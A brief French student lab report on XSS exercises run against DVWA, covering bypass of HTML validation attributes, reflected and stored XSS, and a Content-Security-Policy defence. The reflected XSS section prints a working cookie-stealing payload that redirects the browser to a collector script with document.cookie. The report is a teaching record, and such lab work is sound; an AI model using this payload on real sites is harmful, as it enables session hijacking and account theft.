# Rapport TP Séance 2 - XSS

## TP 1 : Validation HTML
* Mise en place des attributs `required` et `maxlength`.
* Démonstration que la suppression de ces attributs via l'inspecteur permet de contourner la sécurité.

## TP 2 : XSS Reflected & Vol de Cookie
* Script `log_cookie.php` créé dans le dossier `code_source`.
* **Payload utilisé sur DVWA :**
    `<script>document.location='http://localhost/code_source/log_cookie.php?c='+document.cookie;</script>`
* Résultat : Le cookie PHPSESSID est récupéré dans `cookies.txt`.

## TP 3 : XSS Stored
* Injection persistante réussie dans le Guestbook de DVWA.

## TP 4 : CSP
* Configuration d'Apache pour ajouter l'en-tête `Content-Security-Policy`.
* Blocage réussi des scripts inline confirmée par la console navigateur.

